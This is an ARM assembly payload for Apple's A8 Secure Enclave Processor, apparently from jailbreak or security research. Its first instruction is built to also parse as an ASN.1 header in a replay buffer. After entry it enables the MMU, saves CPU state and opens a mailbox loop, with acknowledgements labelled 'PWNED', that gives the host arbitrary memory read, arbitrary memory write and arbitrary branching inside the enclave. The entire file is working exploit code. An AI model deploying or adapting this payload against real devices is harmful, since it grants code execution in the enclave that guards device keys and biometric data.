// SPDX-License-Identifier: GPL-2.0-only
// Copyright (c) 2026 feiyehua

#include "a8_sep_abi.h"

.syntax unified
.arch armv7-a
.arm
.text
.balign 4
.global _start

.type _start, %function
_start:
    @ Encodes to 30 83 10 40 in little-endian: forms an outer ASN.1 SEQUENCE
    @ header (length 0x10404f) for the replay buffer while executing as a
    @ harmless conditional instruction (MI clear on entry) when branched to.
    andsmi r8, r0, r0, lsr r3
    dsb     sy
    mov     r12, #0
    mcr     p15, 0, r12, c8, c7, 0   @ TLBIALL
    dsb     sy
    isb     sy

    mrc     p15, 0, r12, c1, c0, 0   @ Read SCTLR
    orr     r12, r12, #1             @ Set SCTLR.M
    mcr     p15, 0, r12, c1, c0, 0
    isb     sy

    @ Save entry registers and CP15 state at A8_ENTRY_STATE_ADDR..+0x38 for diagnostics
    mov     r12, #A8_ENTRY_STATE_ADDR
    stmia   r12!, {r0-r3}            @ +0x00..+0x0c: r0 (sepbp), r1 (tz0_sz), r2, r3
    str     r10, [r12], #4           @ +0x10: r10
    str     sp, [r12], #4            @ +0x14: sp
    str     lr, [r12], #4            @ +0x18: lr
    mrs     r0, cpsr
    str     r0, [r12], #4            @ +0x1c: cpsr
    mrrc    p15, 0, r0, r1, c2       @ TTBR0 (lo, hi)
    str     r0, [r12], #4            @ +0x20: TTBR0_lo
    str     r1, [r12], #4            @ +0x24: TTBR0_hi
    mrc     p15, 0, r0, c2, c0, 2    @ TTBCR
    str     r0, [r12], #4            @ +0x28: TTBCR
    mrc     p15, 0, r0, c1, c0, 0    @ SCTLR
    str     r0, [r12], #4            @ +0x2c: SCTLR
    mrc     p15, 0, r0, c10, c2, 0   @ MAIR0
    str     r0, [r12], #4            @ +0x30: MAIR0
    mrc     p15, 0, r0, c12, c0, 0   @ VBAR
    str     r0, [r12], #4            @ +0x34: VBAR
    movw    r0, #:lower16:A8_ENTRY_STATE_MAGIC
    movt    r0, #:upper16:A8_ENTRY_STATE_MAGIC @ 'SAVE' (0x53415645)
    str     r0, [r12], #4            @ +0x38: magic
    dsb     sy

    ldr     r0, [r12, #-0x3c]        @ entry r0 (sepbp) as 0xAB notification data
    movw    r1, #0x00ff
    movt    r1, #SEP_ACK_PWNED       @ r1 = 0x00AB00FF
    bl      sep_send
.Ldone:
    bl      sep_recv
.Ldispatch:
    ubfx    r2, r0, #16, #8    @ get opcode
    cmp     r2, #SEP_PWNED_PEEK_OPCODE
    beq     .Lpeek
    cmp     r2, #SEP_PWNED_POKE_ADDR_OPCODE @ opcode 0xC1 receive poke location
    beq     .Lpoke
    cmp     r2, #SEP_PWNED_BRANCH_OPCODE    @ opcode 0xC3 receive branch location to r1
    beq     .Lbranch
    b       .Ldone
.Lpeek:
    ldr     r0, [r1]
    movw    r1, #0x00ff
    movt    r1, #SEP_ACK_PEEK        @ r1 = 0x00AC00FF
    bl      sep_send
    b       .Ldone
.Lpoke:
    mov     r3, r1             @ poke location
    bl      sep_recv
    ubfx    r2, r0, #16, #8    @ get opcode
    cmp     r2, #SEP_PWNED_POKE_DATA_OPCODE @ opcode 0xC2 receive poke data to r1
    bne     .Ldispatch         @ re-dispatch if POKE_DATA failed to arrive
    str     r1, [r3]
    dsb     sy
    b       .Ldone
.Lbranch:
    @ Ensure poked instructions are visible to instruction fetch before branching
    dsb     sy
    mov     r12, #0
    mcr     p15, 0, r12, c7, c5, 0   @ ICIALLU
    mcr     p15, 0, r12, c7, c5, 6   @ BPIALL
    dsb     sy
    isb     sy
    blx     r1

    b       .Ldone
.size _start, . - _start

@ r0 32 bit data
@ r1 32 bit endpoint and opcode
.type sep_send, %function
sep_send:
    movw    r2, #:lower16:A8_SEP_MAILBOX_TX
    movt    r2, #:upper16:A8_SEP_MAILBOX_TX

.Lcheck_full:
    ldr     r3, [r2]
    tst     r3, #A8_SEP_TX_FULL      @ FULL
    bne     .Lcheck_full

.Lsend:
    str     r1, [r2, #0x10]          @ Low 32 bits
    str     r0, [r2, #0x14]          @ High 32 bits
    bx      lr
.size sep_send, . - sep_send

.type sep_recv, %function

@ Receive one AP-to-SEP message. Returns low word in r0, high word in r1.
@ Requires the T7000 SEP MMIO mapping. Polls until a message arrives.
sep_recv:
    movw    r2, #:lower16:A8_SEP_MAILBOX_BASE
    movt    r2, #:upper16:A8_SEP_MAILBOX_BASE

.Lcheck_rx:
    ldr     r0, [r2, #0x08]          @ RX status
    tst     r0, #A8_SEP_RX_EMPTY
    bne     .Lcheck_rx

    ldr     r0, [r2, #0x18]          @ Low 32 bits
    ldr     r1, [r2, #0x1c]          @ High 32 bits
    bx      lr
.size sep_recv, . - sep_recv
